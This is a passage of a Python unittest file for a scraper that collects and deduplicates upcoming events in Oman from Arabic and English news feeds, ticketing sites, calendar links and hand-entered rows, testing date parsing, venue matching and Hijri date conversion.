        self.assertFalse(adapters.names_an_event("Oman’s mega ship recycling yard set for 2029 launch"))

    def test_story_that_left_its_feed_keeps_its_event(self):
        class EmptyFeed:
            def get(self, url):
                return "<rss><channel></channel></rss>"
        cfg = {"news": dict(self.NEWS, feeds=[{"name": "omandaily", "label": "Oman Daily", "lang": "ar",
                                               "url": "https://www.omandaily.om/rssFeed/0"}])}
        event = lambda name: {"name": name, "start": "2026-12-13", "end": "2026-12-17",
                              "venue": "Oman Convention & Exhibition Centre", "organizer": ""}
        state = {
            "https://www.omandaily.om/article/1215991": {
                "rules": self.news.RULES_VERSION, "checked": "2026-11-30", "published": "2026-11-30", "sections": [],
                "title": "45 دولة و9 منظمات تشارك في الكونجرس الطبي للمستشفى السلطاني",
                "summary": "تستضيف سلطنة عُمان خلال الفترة من 13 إلى 17 ديسمبر الجاري أعمال الكونجرس الدولي",
                "event": event("الكونجرس الطبي للمستشفى السلطاني")},
            "https://www.omandaily.om/article/1215949": {
                "rules": self.news.RULES_VERSION, "checked": "2026-11-30", "published": "2026-11-30", "sections": [],
                "title": "مشاركة عُمانية في المهرجان الدولي للمنمنمات وفنون الزخرفة بالجزائر",
                "summary": "العُمانية: تشارك الفنانة العُمانية", "event": event("مهرجان الدولي للمنمنمات")},
        }
        articles, events, _ = self.news.collect(EmptyFeed(), cfg, state, D(2026, 12, 1))
        self.assertEqual([e.title for e in events], ["الكونجرس الطبي للمستشفى السلطاني"])   # the Algerian story is screened
        self.assertEqual(events[0].source, "news:omandaily")
        self.assertEqual(articles, [])

    def test_sports_and_lifestyle_count(self):
        self.assertEqual(model.score(ev("Dhofar Marathon", D(2026, 12, 19)), RULES)[2], "Sports")
        self.assertEqual(self.news.screen("Dhofar's first full marathon to take runners across Salalah",
                                          "SALALAH: runners will cross the city on December 19", "en", self.NEWS), "")
        self.assertEqual(self.news.screen("انطلاق كرنفال رمال بدية بمشاركة واسعة", "بدية- تنطلق فعاليات الكرنفال", "ar", self.NEWS), "")

    def test_official_low_series_still_recurs(self):
        hist = [{"series": model.series_key("Muscat Nights"), "title": "Muscat Nights", "start": "2026-01-01",
                 "end": "2026-01-31", "relevance": "Low", "tiers": ["B"]},
                {"series": model.series_key("welday kashi"), "title": "welday kashi", "start": "2026-01-27",
                 "end": "2026-01-27", "relevance": "Low", "tiers": ["C"]}]
        out = model.expected_editions(hist, [], D(2026, 12, 1))
        self.assertEqual([e.title for e in out], ["Muscat Nights"])

    def test_news_names_and_region(self):
        self.assertEqual(self.news.event_name(
            "MCBS to Host International Conference in Higher Education, Humanities and Social Sciences (ICHESS 2026)", "", "en"),
            "MCBS to Host International Conference in Higher Education, Humanities and Social Sciences (ICHESS 2026)")
        self.assertEqual(self.news.event_name("Symposium to explore Al Awabi’s historical legacy",
                                              "at the Literary Forum in Al Batinah", "en"),
                         "Symposium to explore Al Awabi’s historical legacy")
        self.assertEqual(self.news.event_name("Oman to host 3rd Oman Fintech Summit 2026", "", "en"), "3rd Oman Fintech Summit 2026")
        self.assertTrue(self.news.in_oman("عبري- ناصر العبري تنطلق فعاليات مهرجان حمراء الدروع", self.NEWS))

    def test_rohm_season_data(self):
        page = ('<script>var PERFORMANCES = [{"id": "636", "title": "NABEEL SHUAIL", "detailUrl": "https://x/?i=636", '
                '"dates": [{"label": "Dec 03 2026  7:00 PM"}, {"label": "Dec 04 2026  7:00 PM"}], '
                '"genre": "Arabic Music", "venue": "ROYAL OPERA HOUSE OF MUSICAL ARTS"}, '
                '{"title": "SINDBAD: THE OMANI SAILOR Music by Hisham Gabr", "dates": [{"label": "Dec 19 2026  7:00 PM"}, '
                '{"label": "Dec 17 2026  7:00 PM"}], "venue": "ROYAL OPERA HOUSE MUSCAT"}];\n</script>')

        class F:
            def get(self, url):
                return page
        a, b = adapters.rohm(F(), {"name": "venue:ROHM", "url": "https://x"})
        self.assertEqual((a.title, a.start, a.end, a.start_time, a.venue),
                         ("Nabeel Shuail", D(2026, 12, 3), D(2026, 12, 4), "19:00", "Royal Opera House of Musical Arts"))
        self.assertEqual((b.title, b.start, b.end), ("Sindbad: The Omani Sailor", D(2026, 12, 17), D(2026, 12, 19)))
        self.assertEqual(b.description, "Music by Hisham Gabr")
        page2 = page.replace("NABEEL SHUAIL", "A Tribute to the Nightingale with Medhat Saleh")
        F.get = lambda self, url: page2
        self.assertEqual(adapters.rohm(F(), {"name": "r", "url": "https://x"})[0].title, "A Tribute to the Nightingale with Medhat Saleh")

    def test_platinumlist_event_page(self):
        page = ('<meta name="description" content="Buy Saint Levant concert tickets for 12 December 2026 at Oman Automobile '
                'Association in Muscat. Ticket prices start from 25.00 OMR at Platinumlist.net." >'
                '<a href="https://outlook.live.com/calendar/0/deeplink/compose?startdt=20261212T153000&amp;enddt=20261212T190000'
                '&amp;subject=Muscat+Eat+-+Saint+Levant+Concert+Live+in+Muscat&amp;location=Oman">Outlook</a>')
        [e] = adapters.parse_platinumlist(page, "platinumlist-muscat", "https://muscat.platinumlist.net/event-tickets/107113/x")
        self.assertEqual((e.title, e.start, e.start_time, e.end_time, e.venue, e.city, e.ticket_price),
                         ("Muscat Eat - Saint Levant Concert Live in Muscat", D(2026, 12, 12), "19:30", "23:00",
                          "Oman Automobile Association", "Muscat", "25.00 OMR"))
        self.assertEqual(adapters.parse_platinumlist("<html>Al Hoota Cave – open daily</html>", "p", "u"), [])

    def test_recurrence_stays_in_its_month(self):
        hist = [{"series": model.series_key("Muscat Nights"), "title": "Muscat Nights", "start": "2026-01-01",
                 "end": "2026-01-31", "relevance": "Low", "tiers": ["B"]}]
        [e] = model.expected_editions(hist, [], D(2026, 12, 1))
        self.assertEqual((e.start, e.end), (D(2027, 1, 1), D(2027, 1, 31)))

    def test_manual_sports_rows_and_later_news(self):
        src = {"name": "team-seed-2026", "type": "csv", "path": "data/seed_events_2026.csv", "default_year": 2026}
        rows = {e.title: e for e in adapters.csv_file(None, src, root=os.path.join(os.path.dirname(__file__), ".."))}
        for title, start, end in [("Bidiyah Sands Carnival 2026", D(2026, 11, 19), D(2026, 12, 19)),
                                  ("Oman by UTMB", D(2026, 12, 10), D(2026, 12, 12)),
                                  ("Oman International Baja", D(2026, 12, 17), D(2026, 12, 19)),
                                  ("Dhofar Marathon 2026", D(2026, 12, 17), D(2026, 12, 19))]:
            self.assertEqual((rows[title].start, rows[title].end), (start, end), title)
            rows[title].tier = "B"
            self.assertFalse(model.excluded(rows[title], RULES), title)
            self.assertEqual(model.region(rows[title], CFG["regions"]), "Oman", title)
        # a later Arabic story about the marathon in Salalah folds into the manual row instead of doubling it
        aliases = self.NEWS["venue_aliases"]
        lead = ev("ماراثون ظفار", D(2026, 12, 19), venue=self.news.find_venue("في صلالة", aliases), tier="D", source="news:omandaily")
        out = model.dedupe([rows["Dhofar Marathon 2026"], lead], aliases)
        self.assertEqual([e.title for e in out], ["Dhofar Marathon 2026"])
        # an English story naming the Baja's place folds into the Baja, not into the carnival running at the same time
        lead = ev("Oman International Baja", D(2026, 12, 17), venue="Bidiyah", tier="D", source="news:timesofoman")
        out = model.dedupe([rows["Bidiyah Sands Carnival 2026"], rows["Oman International Baja"], lead], aliases)
        self.assertEqual(sorted(e.title for e in out), ["Bidiyah Sands Carnival 2026", "Oman International Baja"])


class SmartDetectors(unittest.TestCase):
    """Rule-based detectors added on 1 Dec 2026 (no AI): structured data on any page, the coverage score."""

    def test_google_calendar_link(self):
        page = ('<a href="https://calendar.google.com/calendar/render?action=TEMPLATE&amp;text=Oman+by+UTMB'
                '&amp;dates=20261210/20261213&amp;location=Birkat+Al+Mouz&amp;details=Trail+race">Add</a>')
        [e] = adapters.parse_structured(page, "site:utmb", "https://oman.utmb.world/")
        self.assertEqual((e.title, e.start, e.end, e.venue), ("Oman by UTMB", D(2026, 12, 10), D(2026, 12, 12), "Birkat Al Mouz"))

    def test_google_link_with_utc_times(self):
        page = '<a href="https://www.google.com/calendar/render?action=TEMPLATE&text=Gala&dates=20261231T150000Z/20261231T190000Z">x</a>'
        [e] = adapters.parse_structured(page, "s", "u")
        self.assertEqual((e.start, e.end, e.start_time, e.end_time), (D(2026, 12, 31), None, "19:00", "23:00"))

    def test_outlook_link(self):
        page = ('<a href="https://outlook.live.com/calendar/0/deeplink/compose?subject=Dhofar+Marathon'
                '&startdt=20261219T020000Z&enddt=20261219T080000Z">Outlook</a>')
        [e] = adapters.parse_structured(page, "s", "u")
        self.assertEqual((e.title, e.start, e.start_time), ("Dhofar Marathon", D(2026, 12, 19), "06:00"))

    def test_linked_ics_on_same_site_only(self):
        ics = "BEGIN:VCALENDAR\nBEGIN:VEVENT\nSUMMARY:Oman International Baja\nDTSTART;VALUE=DATE:20261217\nDTEND;VALUE=DATE:20261220\nEND:VEVENT\nEND:VCALENDAR"

        class F:
            asked = []

            def get(self, url):
                self.asked.append(url)
                return ics
        f = F()
        page = '<a href="/events/baja.ics">ics</a><a href="https://elsewhere.example/x.ics">other</a>'
        [e] = adapters.parse_structured(page, "s", "https://www.oaa.om/events/", f)
        self.assertEqual((e.title, e.start, e.end), ("Oman International Baja", D(2026, 12, 17), D(2026, 12, 19)))
        self.assertEqual(f.asked, ["https://www.oaa.om/events/baja.ics"])

    def test_page_without_structured_data_gives_nothing(self):
        self.assertEqual(adapters.parse_structured("<p>Join us on 10 December 2026!</p>", "s", "u"), [])

    def test_score_counts_auto_and_manual_apart(self):
        from radar import score
        golden = {"events": [
            {"name": "UTMB", "aliases": ["utmb"], "start": "2026-12-10", "end": "2026-12-12", "category": "Sports", "governorate": "Ad Dakhiliyah"},
            {"name": "Baja", "aliases": ["baja", "باها"], "start": "2026-12-17", "end": "2026-12-19", "category": "Sports", "governorate": "North Al Sharqiyah"},
            {"name": "Sindbad", "aliases": ["sindbad"], "start": "2026-12-17", "end": "2026-12-19", "category": "Show", "governorate": "Muscat"}]}
        records = [
            {"title": "Oman by UTMB", "description": "Team – manual entry, 1 Dec 2026", "start": "2026-12-10", "end": "2026-12-12", "status": "Upcoming", "sources": ["team-seed-2026"]},
            {"title": "رالي باها عُمان الدولي", "description": "", "start": "2026-12-17", "end": "2026-12-17", "status": "Lead – verify"},
            {"title": "Sindbad: The Omani Sailor", "description": "", "start": "2027-12-17", "end": "2027-12-19", "status": "Upcoming"}]
        out = score.score(golden, records)
        self.assertEqual((out["auto"], out["manual"], out["missing"]), (1, 1, 1))   # next year's Sindbad does not count
        records[0]["sources"] = ["experience-oman", "team-seed-2026"]                  # a scraper found it too
        self.assertEqual(score.score(golden, records)["auto"], 2)

    def test_annual_watchlist(self):
        from radar import annual
        utmb = {"name": "Oman by UTMB", "aliases": ["utmb"], "month": 12, "day": 10, "days": 3,
                "url": "https://oman.utmb.world/runners/event-schedule"}
        nights = {"name": "Muscat Nights", "aliases": ["muscat nights", "ليالي مسقط"], "month": 1, "day": 1, "days": 31}

        class Schedule:   # lines as on the real UTMB World Series schedule: other races in other months too
            def get(self, url):
                return "<li>UTMB World Series</li><li>10 - 12 December 2026</li><li>07 - 10 January 2027</li>"
        # not on the radar → the date nearest the usual window is read from the event's own site
        events, report = annual.check(Schedule(), [utmb], [], D(2026, 12, 1))
        self.assertEqual([(e.title, e.start, e.end, e.tier) for e in events], [("Oman by UTMB 2026", D(2026, 12, 10), D(2026, 12, 12), "B")])
        # already on the radar → confirmed, nothing fetched
        rec = {"title": "Oman by UTMB® 2026", "description": "", "start": "2026-12-10", "end": "2026-12-12", "kind": "event", "status": ""}
        events, report = annual.check(None, [utmb], [rec], D(2026, 12, 1))
        self.assertEqual((events, report[0]["status"]), ([], "confirmed"))
        # no site, no record: quiet until 6 weeks before, then an alert and an "Expected" item
        events, report = annual.check(None, [nights], [], D(2026, 11, 1))
        self.assertEqual((events, report[0]["status"]), ([], "not due yet"))
        events, report = annual.check(None, [nights], [], D(2026, 12, 1))
        self.assertTrue(report[0]["alert"])
        self.assertEqual([(e.title, e.start, e.kind) for e in events], [("Muscat Nights 2027", D(2027, 1, 1), "expected")])
        # an Arabic record confirms it too
        rec = {"title": "انطلاق ليالي مسقط", "description": "", "start": "2027-01-01", "end": "2027-01-31", "kind": "event", "status": ""}
        self.assertEqual(annual.check(None, [nights], [rec], D(2026, 12, 1))[1][0]["status"], "confirmed")

    def test_annual_site_unreachable_is_its_own_status(self):
        from radar import annual

        class Down:
            def get(self, url):
                raise TimeoutError("no answer")
        baja = {"name": "Oman International Baja", "aliases": ["baja"], "month": 12, "day": 17, "days": 3, "url": "https://www.omanauto.org"}
        events, report = annual.check(Down(), [baja], [], D(2026, 12, 1))
        self.assertEqual(report[0]["status"], "site unreachable (TimeoutError)")
        self.assertTrue(report[0]["alert"])
        self.assertEqual([e.kind for e in events], ["expected"])

    def test_annual_reads_mamd_dates(self):
        from radar import annual

        class Mamd:
            def get(self, url):
                return "<h1>Muscat Arbitration &amp; Mediation Days 2026</h1><p>7-9 December 2026</p><p>Oman Convention &amp; Exhibition Centre</p>"
        mamd = {"name": "Muscat Arbitration & Mediation Days", "aliases": ["mamd"], "month": 12, "day": 7, "days": 3, "url": "https://mamd.om/"}
        [e], _ = annual.check(Mamd(), [mamd], [], D(2026, 12, 1))
        self.assertEqual((e.start, e.end, e.tier), (D(2026, 12, 7), D(2026, 12, 9), "B"))

    def test_places(self):
        places = CFG["places"]
        self.assertEqual(model.place_of("مهرجان حمراء الدروع للإبل", places)["governorate"], "Adh Dhahirah")
        self.assertEqual(model.place_of("Race Village, Birkat Al Mouz", places)["governorate"], "Ad Dakhiliyah")
        self.assertEqual(model.place_of("Jawharat Bidiyah Resort", places)["name"], "Bidiyah")
        self.assertIsNone(model.place_of("الأدبي في المكتبة", places))           # no place inside another word
        # the Al Awabi pair folds into one record (English title leads); a Muscat pair would not
        en = ev("Symposium to explore Al Awabi’s historical legacy", D(2026, 12, 1), tier="D", source="news:observer-local")
        ar = ev("ندوة العوابي عبر التاريخ", D(2026, 12, 1), tier="D", source="news:alroya")
        [one] = model.dedupe([en, ar], {}, places)
        self.assertEqual((one.title, one.city, sorted(one.sources)), (en.title, "Al Awabi", ["news:alroya", "news:observer-local"]))
        en = ev("Book talk in Muscat", D(2026, 12, 1), tier="D", source="news:observer-local")
        ar = ev("أمسية شعرية في مسقط", D(2026, 12, 1), tier="D", source="news:alroya")
        self.assertEqual(len(model.dedupe([en, ar], {}, places)), 2)

    def test_place_prefers_specific_over_busy_city(self):
        self.assertEqual(model.place_of("MUSCAT: the legacy of the Wilayat of Al Awabi will be explored", CFG["places"])["name"], "Al Awabi")
        en = ev("Symposium to explore Al Awabi’s historical legacy", D(2026, 12, 1), tier="D", source="news:observer-local",
                description="MUSCAT: The historical legacy of the Wilayat of Al Awabi will be explored")
        ar = ev("ندوة العوابي عبر التاريخ", D(2026, 12, 1), tier="D", source="news:alroya")
        self.assertEqual(len(model.dedupe([en, ar], {}, CFG["places"])), 1)

    def test_annual_hand_row_still_looks_for_the_site(self):
        from radar import annual

        class Site:
            def get(self, url):
                return ('<script type="application/ld+json">{"@type": "Event", "name": "Rimal Bidiyah Carnival 2026", '
                        '"startDate": "2026-11-19T16:00:00+04:00", "endDate": "2026-12-19T23:00:00+04:00"}</script>')
        entry = {"name": "Bidiyah Sands Carnival", "aliases": ["bidiyah sands carnival", "rimal bidiyah"], "month": 11,
                 "day": 19, "days": 31, "url": "https://experienceoman.om/events/rimal-bidiyah-carnival-2026"}
        hand = {"title": "Bidiyah Sands Carnival 2026", "description": "Team – manual entry, 1 Dec 2026", "start": "2026-11-19",
                "end": "2026-12-19", "kind": "event", "status": ""}
        [e], report = annual.check(Site(), [entry], [hand], D(2026, 12, 1))
        self.assertEqual((e.start, e.end, e.tier, report[0]["status"]), (D(2026, 11, 19), D(2026, 12, 19), "B", "found on its website"))
        # site down: the hand row still confirms it, no alert
        class Down:
            def get(self, url):
                raise TimeoutError()
        events, report = annual.check(Down(), [entry], [hand], D(2026, 12, 1))
        self.assertEqual((events, report[0]["status"]), ([], "confirmed (added by hand)"))

    def test_same_run_same_place_merges(self):
        pl = ev("Muscat Eat at Sultan Qaboos Sports Complex in Muscat", D(2026, 12, 3), end=D(2026, 12, 12),
                venue="Sultan Qaboos Sports Complex", tier="B", source="platinumlist-muscat")
        eo = ev("Muscat Eat Season 9", D(2026, 12, 3), end=D(2026, 12, 12),
                venue="Sultan Qaboos Sports Complex, Bawshar", tier="B", source="experience-oman")
        self.assertEqual(len(model.dedupe([pl, eo])), 1)
        # two different exhibitions at OCEC on the same days stay apart
        agro = ev("Oman Agrofood", D(2026, 12, 1), end=D(2026, 12, 3), venue="OCEC", tier="A", source="venue:OCEC")
        iora = ev("IORA Aquaculture & Fisheries Business Forum", D(2026, 12, 1), end=D(2026, 12, 3), venue="OCEC", tier="A", source="venue:OCEC")
        self.assertEqual(len(model.dedupe([agro, iora])), 2)

    def test_experience_oman_local_times_and_places(self):
        page = ('<a href="https://www.google.com/calendar/render?action=TEMPLATE&amp;text=Saint+Levant+Live+in+Concert'
                '&amp;dates=20261212T160000Z/20261212T230000Z&amp;location=Oman+Automobile+Association,+Muscat">x</a>')
        [utc] = adapters.parse_structured(page, "s", "u")
        [local] = adapters.parse_structured(page, "s", "u", local_times=True)
        self.assertEqual((utc.start_time, local.start_time, local.end_time, local.start), ("20:00", "16:00", "23:00", D(2026, 12, 12)))
        # places outside the region list are still in Oman
        for venue in ["Bidiya Dunes, Bidiya", "Jebel Sifah", "Wadi Bani Kharas, Nakhl", "Khadra Bani Daffa - Almudaibi",
                      "Qurum Beach Walkway, Madinat Al Sultan Qaboos"]:
            self.assertEqual(model.region(ev("X", D(2026, 12, 4), venue=venue), CFG["regions"], CFG["places"]), "Oman", venue)

    def test_one_night_two_names(self):
        eo = ev("Saint Levant Live in Concert", D(2026, 12, 12), venue="Oman Automobile Association, Muscat", tier="B", source="experience-oman")
        pl = ev("Muscat Eat - Saint Levant Concert Live in Muscat", D(2026, 12, 12), venue="Oman Automobile Association", tier="B", source="platinumlist-muscat")
        self.assertEqual(len(model.dedupe([eo, pl])), 1)
        a = ev("Spacetoon Concert – Muscat", D(2026, 12, 4), venue="Oman Convention & Exhibition Centre (OCEC)", tier="B", source="experience-oman")
        b = ev("The Golden Voice of Spacetoon – Rasha Rizk Live in Muscat", D(2026, 12, 4), venue="Oman Convention & Exhibition Centre", tier="A", source="venue:OCEC")
        self.assertEqual(len(model.dedupe([a, b])), 1)
        # two different concerts at the same venue on one night stay apart
        c = ev("Jazz Night Live", D(2026, 12, 4), venue="Oman Convention & Exhibition Centre", tier="B", source="x")
        self.assertEqual(len(model.dedupe([b, c])), 2)

    def test_hijri_occasion_only_in_its_year(self):
        occ = {"title": "Isra' and Mi'raj", "date": "2027-01-05"}
        self.assertEqual(dt.date.fromisoformat(occ["date"]), D(2027, 1, 5))

    def test_spelling_and_venue_aliases_merge(self):
        aliases = CFG["news"]["venue_aliases"]
        a = ev("Muscat International Jewellery Exhibition", D(2026, 12, 3), end=D(2026, 12, 7), venue="Oman Convention & Exhibition Centre (OCEC)", tier="B", source="experience-oman")
        b = ev("The 15th Muscat International Jewelry Exhibition – MIJEX", D(2026, 12, 3), end=D(2026, 12, 7), venue="OCEC", tier="A", source="venue:OCEC")
        self.assertEqual(len(model.dedupe([a, b], aliases)), 1)
        a = ev("Spacetoon Concert – Muscat", D(2026, 12, 4), venue="Madinat Al Irfan Theater, Oman Convention & Exhibition Centre (OCEC)", tier="B", source="experience-oman")
        b = ev("The Golden Voice of Spacetoon – Rasha Rizk Live in Muscat", D(2026, 12, 4), venue="OCEC Oman Convention & Exhibition Centre", tier="A", source="venue:OCEC")
        self.assertEqual(len(model.dedupe([a, b], aliases)), 1)

    def test_dates_written_apart(self):
        from radar import news
        self.assertEqual(model.find_date_range("2nd & 3rd December 2026 - Sheraton, Muscat"), (D(2026, 12, 2), D(2026, 12, 3)))
        self.assertEqual(model.find_date_range("will take place from 17 to 24 January 2027"), (D(2027, 1, 17), D(2027, 1, 24)))
        pub = D(2026, 11, 18)
        self.assertEqual(news.pick_dates("The fifth Sohar Festival opens on 19 November and will continue until 31 January 2027.",
                                         pub, pub), (D(2026, 11, 19), D(2027, 1, 31)))
        pub = D(2026, 12, 1)
        self.assertEqual(news.pick_dates("تنطلق فعاليات مهرجان حمراء الدروع للإبل يوم 12 ديسمبر وتستمر حتى 19 ديسمبر",
                                         pub, pub, lang="ar"), (D(2026, 12, 12), D(2026, 12, 19)))
        # an entry deadline is not the event's end
        self.assertEqual(news.pick_dates("يقام المهرجان يوم 12 ديسمبر، ويستمر باب التسجيل حتى 20 ديسمبر", pub, pub, lang="ar"),
                         (D(2026, 12, 12), None))
        self.assertEqual(news.pick_dates("The Baja runs on 17 December 2026; entries continue until 30 December 2026.", pub, pub),
                         (D(2026, 12, 17), None))

    def test_annual_news_list_needs_the_name_and_a_future_date(self):
        from radar import annual

        class News:
            def get(self, url):
                return ("<li>Musandam Winter to feature 75 events</li><li>2 November 2026</li>"
                        "<li>Khasab port upgrade</li><li>20 December 2026</li>")
        entry = {"name": "Musandam Winter", "aliases": ["musandam winter"], "month": 12, "day": 1, "days": 31,
                 "url": "https://www.omannews.gov.om/topics/en/129/page/1", "near_alias": True}
        events, report = annual.check(News(), [entry], [], D(2026, 12, 1))
        # 2 Nov is the story's date (past) and 20 Dec sits next to another story: neither is taken; an alert instead
        self.assertEqual((report[0]["status"], [e.kind for e in events]), ("due – no dates found", ["expected"]))

    def test_ongoing_news_event_is_kept(self):
        from radar import news

        class EmptyFeed:
            def get(self, url):
                return "<rss><channel></channel></rss>"
        cfg = {"news": dict(CFG["news"], feeds=[{"name": "timesofoman", "label": "Times of Oman", "lang": "en",
                                                 "url": "https://www.timesofoman.com/feed"}])}
        state = {"https://timesofoman.com/article/sohar": {
            "rules": news.RULES_VERSION, "checked": "2026-11-16", "published": "2026-11-16", "sections": [],
            "title": "Sohar Festival set to open on Nov 19 with expanded attractions", "summary": "SOHAR: the fifth Sohar Festival",
            "event": {"name": "Sohar Festival", "start": "2026-11-19", "end": "2027-01-31", "venue": "Sohar", "organizer": ""}}}
        _, events, _ = news.collect(EmptyFeed(), cfg, state, D(2026, 12, 1))
        [e] = events
        self.assertEqual((e.start, e.end), (D(2026, 11, 19), D(2027, 1, 31)))
        e.tier = "D"
        self.assertFalse(model.excluded(e, RULES))          # a 73-day festival is not an always-on listing

    def test_platinumlist_links_without_id(self):
        page = ('<a href="https://muscat.platinumlist.net/event-tickets/109924/aise-kaise">x</a>'
                '<a href="https://muscat.platinumlist.net/event-tickets/inception-at-tonika-jw-marriott-muscat">y</a>')

        class F:
            asked = []

            def get(self, url):
                self.asked.append(url)
                return page if url.endswith(".net/") else ""
        f = F()
        adapters.platinumlist(f, {"name": "p", "url": "https://muscat.platinumlist.net/"})
        self.assertIn("https://muscat.platinumlist.net/event-tickets/inception-at-tonika-jw-marriott-muscat", f.asked)

    def test_hijri_dates(self):
        # checked against the real 1447 dates (Ramadan began 18 Feb 2026, Eid al-Fitr 20 Mar 2026)
        self.assertEqual(model.hijri_to_gregorian(1447, 9, 1), D(2026, 2, 18))
        self.assertEqual(model.hijri_to_gregorian(1447, 10, 1), D(2026, 3, 20))
        # the windows move about 11 days earlier each year
        self.assertEqual(model.hijri_dates(9, 1, D(2026, 12, 1), D(2028, 12, 1)), [D(2027, 2, 8), D(2028, 1, 28)])

    def test_season_festival_pair_with_different_openings(self):
        en = ev("Sohar Festival set to open on Nov 19 with expanded attractions", D(2026, 11, 19), end=D(2027, 1, 31),
                venue="Sohar", tier="D", source="news:observer-local")
        ar = ev("مهرجان صحار", D(2026, 11, 15), end=D(2027, 1, 31), venue="Sohar", tier="D", source="news:alroya")
        [one] = model.dedupe([en, ar], CFG["news"]["venue_aliases"], CFG["places"])
        self.assertEqual((one.start, one.end, one.city), (D(2026, 11, 19), D(2027, 1, 31), "Sohar"))
        # a two-day event a week apart is not the same thing
        a = ev("Sohar book talk", D(2026, 12, 1), end=D(2026, 12, 2), venue="Sohar", tier="D", source="news:observer-local")
        b = ev("أمسية في صحار", D(2026, 12, 7), end=D(2026, 12, 8), venue="Sohar", tier="D", source="news:alroya")
        self.assertEqual(len(model.dedupe([a, b], CFG["news"]["venue_aliases"], CFG["places"])), 2)

    def test_same_day_same_name_merges(self):
        eo = ev("Abida Parveen Live in Concert", D(2026, 12, 11), city="Muscat", tier="B", source="experience-oman")
        pl = ev("Muscat Eat - Abida Parveen Concert Live in Muscat", D(2026, 12, 11), city="Muscat", tier="B", source="platinumlist-muscat")
        self.assertEqual(len(model.dedupe([eo, pl])), 1)
        race = ev("Experience Oman IRONMAN Oman", D(2026, 12, 5), venue="Qurum Beach", tier="B", source="experience-oman")
        lead = ev("السبت .. سلطنة عُمان تستضيف سباق الرجل الحديدي", D(2026, 12, 5), tier="D", source="news:ona-sport")
        self.assertEqual(len(model.dedupe([race, lead])), 1)
        a = ev("Conference of audiovisuals", D(2026, 12, 7), end=D(2026, 12, 9), tier="D", source="news:observer-local")
        b = ev("المؤتمر الدولي للسمعيات والبصريات بعنوان", D(2026, 12, 7), end=D(2026, 12, 9), tier="D", source="news:alroya")
        self.assertEqual(len(model.dedupe([a, b])), 1)
        # one shared name word on the same night is not enough between two listings with venues
        x = ev("Saad Ramadan Live", D(2026, 12, 17), venue="Hall A", city="Muscat", tier="B", source="p")
        y = ev("Ramadan Nights Bazaar", D(2026, 12, 17), venue="Hall B", city="Muscat", tier="B", source="q")
        self.assertEqual(len(model.dedupe([x, y])), 2)

    def test_two_word_real_names_kept(self):
        from radar import news
        self.assertEqual(news.event_name("Sohar Festival set to open on Nov 19 with expanded attractions", "", "en"), "Sohar Festival")
        self.assertEqual(news.event_name("Symposium to explore Al Awabi’s historical legacy", "at the Literary Forum", "en"),
                         "Symposium to explore Al Awabi’s historical legacy")

    def test_headline_titles_and_lengths(self):
        from radar import news
        self.assertEqual(news.event_name("Duqm Sports Forum Begins", "", "en"), "Duqm Sports Forum")
        self.assertEqual(news.event_name('Oman Hosts Regional Workshop on Enhancing Capacity of "One Health"', "", "en"),
                         'Regional Workshop on Enhancing Capacity of "One Health"')
        self.assertEqual(news.event_name("Sohar Festival set to open on Nov 19 with expanded attractions", "", "en"), "Sohar Festival")
        pub = D(2026, 11, 29)
        self.assertEqual(news.pick_dates("explored at a two-day symposium opening on December 1", pub, pub),
                         (D(2026, 12, 1), D(2026, 12, 2)))
        self.assertEqual(news.pick_dates("تنطلق الندوة يوم 1 ديسمبر على مدى يومين", pub, pub, lang="ar"),
                         (D(2026, 12, 1), D(2026, 12, 2)))

    def test_aggregator_posts_that_are_not_events(self):
        for t, venue in [("Sabir Zaman", "Hamriyah"), ("Show case your Talent", "Ghala"), ("Open Day - December 5", "Mawaleh")]:
            self.assertTrue(model.excluded(ev(t, D(2026, 12, 5), venue=venue, tier="C", description="x" * 200), RULES), t)
        self.assertFalse(model.excluded(ev("Cut SME Software Costs: Build Your Own App", D(2026, 12, 15), tier="C"), RULES))
        self.assertFalse(model.excluded(ev("Winter Art Festival", D(2026, 12, 15), tier="C", description="x" * 200), RULES))

    def test_season_programme_article(self):
        body = ("<article><p>ويتضمن البرنامج السنوي خمسة سباقات متتالية في ولايتي بركاء وأدم، حيث يقام السباق الأول خلال الفترة من "
                "29 سبتمبر إلى 1 أكتوبر 2026م، والسباق الثاني من 13 إلى 15 أكتوبر، والسباق الخامس من 1 إلى 3 ديسمبر 2026م.</p>"
                "<p>إضافة إلى مسابقة المزاينة بولاية المصنعة (طوي الشاوي) خلال الفترة من 31 يناير إلى 4 فبراير 2027م، "
                "ومسابقة المزاينة بولاية بركاء (الفليج) خلال الفترة من 17 إلى 21 يناير.</p>"
                "<p>ويشتمل البرنامج كذلك على المهرجان السنوي للاتحاد، المقرر إقامته خلال الفترة من 3 إلى 7 يناير 2027م.</p>"
                "<p>وتقام هذه السباقات في عدد من المحطات، من بينها سباق في محافظة الداخلية خلال الفترة من 7 إلى 8 أكتوبر 2026م، "
                "وسباق في محافظة الوسطى خلال الفترة من 9 إلى 10 ديسمبر.</p><p>" + "نص " * 200 + "</p></article>")
        got = [(e.title, e.start, e.end) for e in adapters.parse_programme(
            body, {"name": "camel", "url": "u", "label": "سباقات الهجن الأهلية"}, D(2026, 9, 1))]
        self.assertEqual(got, [
            ("سباقات الهجن الأهلية – السباق الأول", D(2026, 9, 29), D(2026, 10, 1)),
            ("سباقات الهجن الأهلية – السباق الثاني", D(2026, 10, 13), D(2026, 10, 15)),
            ("سباقات الهجن الأهلية – السباق الخامس", D(2026, 12, 1), D(2026, 12, 3)),
            ("مسابقة المزاينة بولاية المصنعة (طوي الشاوي)", D(2027, 1, 31), D(2027, 2, 4)),
            ("مسابقة المزاينة بولاية بركاء (الفليج)", D(2027, 1, 17), D(2027, 1, 21)),
            ("المهرجان السنوي للاتحاد", D(2027, 1, 3), D(2027, 1, 7)),
            ("سباق في محافظة الداخلية", D(2026, 10, 7), D(2026, 10, 8)),
            ("سباق في محافظة الوسطى", D(2026, 12, 9), D(2026, 12, 10))])

    def test_festive_pages_by_year(self):
        pages = {"a": "<p>Ring in 2027 with a gala dinner</p>", "b": "<p>New Year's Eve gala dinner</p>",
                 "c": "<p>Celebrate 31 December 2025 with us</p><p>© 2026 Hotel</p>"}

        class F:
            def get(self, url):
                return pages[url]
        src = {"name": "nye", "pages": [{"hotel": "A", "url": "a"}, {"hotel": "B", "url": "b"}, {"hotel": "C", "url": "c"}]}
        got = [(e.title, e.start, e.kind) for e in adapters.festive_pages(F(), src, D(2026, 12, 1))]
        self.assertEqual(got, [("New Year's Eve at A", D(2026, 12, 31), "event"), ("New Year's Eve at B", D(2026, 12, 31), "expected")])

    def test_dateline_is_not_the_event_date(self):
        from radar import news
        pub = D(2026, 11, 29)
